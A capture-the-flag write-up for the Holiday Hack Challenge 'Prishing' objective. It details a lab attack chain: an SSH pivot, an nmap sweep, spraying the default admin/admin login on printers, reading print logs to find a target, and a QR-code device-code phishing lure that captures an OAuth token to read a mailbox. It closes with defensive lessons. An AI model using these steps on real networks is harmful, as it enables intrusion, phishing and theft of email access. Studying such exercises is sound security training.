# OBJECTIVE - Prishing #
Difficulty: ❄️❄️❄️

[Direct Link](https://prishing-n3hqlk6evt752.gx.holidayhackchallenge.com/)

## OBJECTIVE : ##
>Tinsel Upatree in the Grand Gallery has a signed statement of work for an authorized job inside Frost Tower. Hear the briefing, get the team in, and enter the flag from the FrostLink Engineering employee's mailbox in your badge. Tinsel's terminal opens after five completed challenges and the full briefing.

#

## HINTS: ##
<details>
  <summary>Hints provided for Prishing</summary>

>- nmap through proxychains crawls: a SOCKS proxy can't carry SYN packets, so every probe becomes a full proxied connection. From your attack node, `ssh -p 2222 user@localhost` lands you on the pivot host inside the network, and its nmap can sweep the whole subnet in seconds.
>- Once you have a foothold, look for devices on the internal network nobody bothers to secure. Their default logins are rarely changed.
>- Printers plus phishing. Kyle Parrish wrote up a real engagement that followed this path, from default printer credentials to print logs to a QR-code device-code phish: [Don't Say It...Prishing?](https://kyleparrish.com/posts/prishing-printer-phishing/)

</details>

#

## PROCEDURE : ##

This objective recreates a real red-team technique: pivot into a flat network, abuse a neglected printer, mine its print logs for a target identity, then run a **device-code phishing** attack delivered as a QR code on a printed "certificate" to steal an OAuth token and read the victim's mailbox.

### Foothold & the pivot ###

The attack node (`cloud-vm`) is reached with the provided creds (`ssh -p 2222 attacker@<ip>`, password `attacker`). Its banner hands us the methodology: a SOCKS5 proxy on `localhost:1080` into the internal network, but a warning that nmap through proxychains is painfully slow (SOCKS can't carry raw SYN packets, so every probe degrades to a full TCP connect).

The loot is in `~/artifacts/frostlink-implant.sh`, which documents the real pivot:
```
ssh -i ~/.ssh/id_rsa -p 2222 user@localhost
```
Key-based auth as **`user`** (not `attacker`) using `~/.ssh/id_rsa`. That drops us onto the **compromised host** sitting *inside* `10.10.1.0/24`, where nmap can SYN scan natively.

### Native subnet sweep ###

From the pivot:
```bash
nmap -sS -T4 -p- 10.10.1.0/24 --open
```
The whole /24 scans in ~10 seconds. Nine live hosts, the interesting ones being **four HP MFPs**:

| IP | Host | Dept |
|----|------|------|
| 10.10.1.50 | yuleprint-mfp-finance | Finance |
| 10.10.1.51 | sleighbell-mfp-hr | HR |
| 10.10.1.52 | tinselmark-mfp-it | IT |
| 10.10.1.53 | peppermint-mfp-legal | Legal |

All expose the EWS web admin (80) and raw print (9100).

### Default printer credentials ###

Each printer's `/login` is a plain `POST` (`username` + `password`). A quick spray shows the oldest default in the book works:
```bash
curl -s -o /dev/null -w "%{http_code} %{redirect_url}" -d "username=admin&password=admin" http://10.10.1.50/login
# -> 302 http://10.10.1.50/admin
```
**`admin` / `admin`** logs in on the EWS.

### Print logs reveal the target ###

The authenticated nav exposes `/admin/logs` (print history), `/admin/settings`, and `/admin/direct-print`. The Finance printer's **Job Log** lists every print job with **user and department** pulled from the directory:

- **`jfrostington`** — **FrostLink Engineering** — `FrostLink_Orbital_Parameters_v6.pdf`, `Satellite_Mesh_Network_Config.pdf`

He is the only *FrostLink Engineering* user in the logs, which matches the objective's "FrostLink Engineering employee". `/admin/settings` additionally leaks the environment: SMTP `smtp.frosttower.com`, LDAP `ldap.frosttower.com` → domain **frosttower.com** → `jfrostington@frosttower.com`.

### Device-code QR phish ###

The engagement's phishing infrastructure (from the badge's **Services** / **Bookmarks** pages):

- **Phishing landing** `:5000` — `/claim?user=<username>` creates a device-code session and forwards the victim to Snowsoft device sign-in; `/admin` is the **Session Monitor** that shows the captured token.
- **Snowsoft** (Frost Tower's identity tenant) — device login `:8081/devicelogin`, Graph API `:8081/v1.0/`, Graph Explorer `:8083/explorer`.
- **ntfy-alerts** `:8082/printer-phish` — live event feed.

On the pivot, build the payload — a QR pointing at the claim URL for our target, wrapped in the "reward certificate" lure by the provided generator:
```bash
qrencode -o /tmp/qr.png "http://<landing>:5000/claim?user=jfrostington"
python3 /opt/tools/create_certificate.py -t jfrostington -q /tmp/qr.png -o /tmp/certificate.pdf
```
Then deliver it straight to the printer's queue using our admin cookie:
```bash
curl -s -b /tmp/c50.txt -F "file=@/tmp/certificate.pdf;type=application/pdf" http://10.10.1.50/admin/direct-print
```

### Token capture ###

Within seconds the Session Monitor (`:5000/admin`) shows the **jfrostington** session walk through *Created → QR scanned → Authorized → Token captured*, with scopes **`Mail.Read User.Read Files.Read`** and the full access token available to copy.

<img width="1408" height="567" alt="image" src="https://github.com/user-attachments/assets/31296b56-f4a6-4988-99c8-b65e60249195" />


### Read the mailbox → flag ###

Paste the token into Snowsoft Graph Explorer and query the mailbox:
```
GET /v1.0/me/messages
```
The EYES ONLY message from Jack Frost (`msg-009`, subject *"FrostLink Master Launch Authorization — DO NOT FORWARD"*) holds the flag. Fetch the full body:
```
GET /v1.0/me/messages/msg-009
```
The **Master Launch Authorization Code** in `body.content` is the flag:

> **`HHC26{pr1nt3r_ph1sh1ng_1s_r3al_thr3at}`**

<img width="1635" height="512" alt="image" src="https://github.com/user-attachments/assets/c5b4dd0b-130e-46d4-a25b-c9a025679fdb" />


## LESSONS LEARNED : ##

- **SOCKS proxies can't carry SYN packets.** proxychains forces nmap into full-connect scans, which crawl across a /24. Pivoting to an internal host (SSH + native SYN scan) is dramatically faster — minutes to seconds.
- **MFPs are soft targets.** Network printers are rarely patched or re-credentialed; default `admin`/`admin` EWS access is common, and their **print/job logs are an intelligence goldmine** — usernames, departments, document titles, SMTP/LDAP config — because the username/department come straight from the directory.
- **Device-code phishing** steals a live OAuth token without ever touching the victim's password or MFA secret. The victim simply authorizes a legitimate-looking device code (here via a QR on a printed lure), and the attacker polls for the resulting access token.
- **Defences:** change printer default credentials and restrict EWS access; segment/ACL printer management interfaces; disable the device-code grant flow (or scope/conditional-access restrict it) for tenants that don't need it; monitor for device-code sign-ins from unexpected locations.
